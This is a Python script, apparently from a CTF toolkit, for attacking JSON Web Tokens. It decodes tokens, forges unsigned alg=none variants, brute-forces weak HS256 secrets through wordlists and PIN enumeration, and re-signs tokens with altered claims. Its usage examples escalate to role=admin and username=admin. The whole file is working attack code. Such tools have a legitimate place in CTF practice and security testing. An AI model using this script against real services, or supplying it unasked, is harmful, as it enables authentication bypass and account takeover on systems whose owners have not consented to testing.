#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""jwt_attack.py — JWT 解析 / alg=none 伪造 / HS256 弱密钥字典/PIN 爆破 / HS256 重签（CTFkit 原创 · web 扩展）

动作：
  decode  解出 header / payload（base64url 自动补填充），提示 alg、exp 等
  none    伪造 alg=none 的两版 token（去掉签名 / 尾部留点），看服务端是否接受无签名
  brute   对 HS256 做 HMAC-SHA256 比对找弱密钥：--secrets 内联 / --wordlist 字典 /
          --digits N 枚举 N 位纯数字 PIN（0000~9999，保留前导零，如 0721）
  forge   用 --secret 对修改后的 payload 做 HS256 重签/伪造：
          --set role=admin --set username=admin（可多次传，也可逗号/换行分隔多组）

用法示例：
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode decode
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode brute --secrets "secret,password,123456"
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode brute --digits 4
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode forge --secret 0721 --set role=admin --set username=admin
"""
import argparse
import base64
import hashlib
import hmac
import json
import re
import sys

DEFAULT_SECRETS = ["secret", "password", "123456", "admin", "jwt", "key", "changeme", "flag", "test"]
MAX_DIGITS = 8


def b64d(s):
    s = s.strip()
    pad = "=" * ((4 - len(s) % 4) % 4)
    return base64.urlsafe_b64decode(s + pad)


def b64e(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def parse(token):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError("不是三段式 JWT（应为 header.payload.signature）")
    header = json.loads(b64d(parts[0]).decode("utf-8"))
    payload = json.loads(b64d(parts[1]).decode("utf-8"))
    return parts, header, payload


def parse_sets(raw_list):
    """解析 --set 列表：支持多次 --set k=v，也支持单个参数里用逗号/换行分隔多组。"""
    out = {}
    for raw in raw_list or []:
        for line in str(raw).splitlines():
            line = line.strip()
            if not line:
                continue
            for part in re.split(r",(?=[A-Za-z0-9_.-]+\s*=)", line):
                part = part.strip()
                if not part:
                    continue
                if "=" not in part:
                    raise ValueError("--set 格式应为 key=value，收到 %r" % part)
                key, value = part.split("=", 1)
                key = key.strip()
                if not key:
                    raise ValueError("--set 的 key 不能为空：%r" % part)
                out[key] = value.strip()
    return out


def fail(a, msg):
    print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
    return 2


def main():
    ap = argparse.ArgumentParser(description="JWT 工具：decode 解析 / none 伪造 / brute 爆破（字典或 PIN 枚举）/ forge HS256 重签",
                                 epilog="示例: jwt_attack.py --token \"eyJ...\" --mode forge --secret 0721 --set role=admin --set username=admin")
    ap.add_argument("--token", required=True, help="JWT 字符串（header.payload.signature）")
    ap.add_argument("--mode", choices=["decode", "none", "brute", "forge"], default="decode", help="动作")
    ap.add_argument("--secrets", default="", help="brute：内联候选密钥（逗号分隔）")
    ap.add_argument("--wordlist", default="", help="brute：字典文件路径（每行一个）")
    ap.add_argument("--digits", type=int, default=0, help="brute：枚举 N 位纯数字 PIN（0000~9999，保留前导零）")
    ap.add_argument("--secret", default="", help="forge：HS256 签名密钥（如 0721）")
    ap.add_argument("--set", dest="sets", action="append", default=[], metavar="KEY=VALUE",
                    help="forge：修改/新增 payload 字段，可多次传（如 --set role=admin --set username=admin）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    try:
        parts, header, payload = parse(a.token)
    except Exception as e:
        return fail(a, "解析 JWT 失败: %s" % e)
    sig_b64 = parts[2]
    findings = []
    alg = str(header.get("alg", ""))
    if alg.lower() == "none":
        findings.append("header 里 alg=none（服务端若接受无签名 token 可任意伪造）")
    if isinstance(payload, dict) and "exp" in payload:
        findings.append("payload 带 exp=%s（过期时间戳，注意是否校验）" % payload.get("exp"))

    payload_obj = {"ok": True, "header": header, "payload": payload, "alg": alg,
                   "sig_len": len(b64d(sig_b64)) if sig_b64 else 0, "findings": findings}
    log = ["[JWT] alg=%s 签名长度=%d" % (alg, payload_obj["sig_len"]),
           "  header : %s" % json.dumps(header, ensure_ascii=False),
           "  payload: %s" % json.dumps(payload, ensure_ascii=False)]
    log += ["  [!] " + f for f in findings]

    if a.mode == "none":
        h2 = dict(header)
        h2["alg"] = "none"
        body = b64e(json.dumps(h2, separators=(",", ":")).encode()) + "." + parts[1]
        forged = [body + ".", body]   # 结尾带点（标准三段）与不带点两版
        payload_obj["forged"] = forged
        log += ["[none 伪造 1] " + forged[0], "[none 伪造 2] " + forged[1]]
    elif a.mode == "brute":
        cands = [s.strip() for s in a.secrets.replace("，", ",").split(",") if s.strip()] or []
        if a.wordlist:
            try:
                with open(a.wordlist, encoding="utf-8", errors="replace") as f:
                    cands += [ln.strip() for ln in f if ln.strip()]
            except OSError as e:
                return fail(a, "读不到 wordlist: %s" % e)
        if a.digits < 0 or a.digits > MAX_DIGITS:
            return fail(a, "--digits 仅支持 1~%d 位纯数字（收到 %s）" % (MAX_DIGITS, a.digits))
        if not cands and not a.digits:
            cands = list(DEFAULT_SECRETS)
        signing_input = (parts[0] + "." + parts[1]).encode()
        try:
            target = b64d(sig_b64)
        except Exception:
            target = b""
        if alg.upper() != "HS256":
            findings.append("注意：当前 alg=%s，brute 只按 HS256 校验" % alg)

        found = None
        tried = 0
        seen = set()

        def check(sec):
            nonlocal found, tried
            if sec in seen:
                return False
            seen.add(sec)
            tried += 1
            if target and hmac.new(sec.encode("utf-8"), signing_input, hashlib.sha256).digest() == target:
                found = sec
                return True
            return False

        for sec in cands:
            if check(sec):
                break
        if found is None and a.digits > 0:
            # 纯数字 PIN 枚举：zfill 保留前导零（0721 不会变成 721）
            for i in range(10 ** a.digits):
                if check(str(i).zfill(a.digits)):
                    break

        payload_obj["tried"] = tried
        payload_obj["found_secret"] = found
        if a.digits > 0:
            payload_obj["digits"] = a.digits
            payload_obj["pin_space"] = 10 ** a.digits
        if found:
            findings.append("弱密钥命中: %r（HS256 密钥可被字典/PIN 枚举爆破）" % found)
            log.append("[爆破] 命中弱密钥: %r（试了 %d 个）" % (found, tried))
        else:
            log.append("[爆破] 试了 %d 个候选，没命中" % tried)
        if a.digits > 0 and found is None:
            log.append("[爆破] 已枚举 %0*d ~ %0*d 共 %d 个 PIN" % (a.digits, 0, a.digits, 10 ** a.digits - 1, 10 ** a.digits))
    elif a.mode == "forge":
        secret = a.secret if a.secret is not None else ""
        if not secret:
            return fail(a, "--mode forge 需要 --secret <HS256 签名密钥>（例如 --secret 0721）")
        if not isinstance(payload, dict):
            return fail(a, "payload 不是 JSON 对象，无法 --set 修改字段")
        try:
            changes = parse_sets(a.sets)
        except ValueError as e:
            return fail(a, str(e))
        h2 = dict(header)
        h2["alg"] = "HS256"
        p2 = dict(payload)
        p2.update(changes)
        h_enc = b64e(json.dumps(h2, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
        p_enc = b64e(json.dumps(p2, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
        signing_input = (h_enc + "." + p_enc).encode("utf-8")
        sig = b64e(hmac.new(secret.encode("utf-8"), signing_input, hashlib.sha256).digest())
        forged_token = h_enc + "." + p_enc + "." + sig
        payload_obj["secret"] = secret
        payload_obj["changed"] = changes
        payload_obj["forged_payload"] = p2
        payload_obj["forged_token"] = forged_token
        payload_obj["forged"] = [forged_token]
        if changes:
            findings.append("HS256 重签成功，修改字段: %s" % ", ".join("%s=%s" % (k, v) for k, v in changes.items()))
        else:
            findings.append("HS256 重签成功（未修改 payload 字段）")
        log += ["[forge HS256] 修改字段: %s" % (json.dumps(changes, ensure_ascii=False) if changes else "（无）"),
                "[forge HS256] 完整 JWT:",
                forged_token]
    print(json.dumps(payload_obj, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())
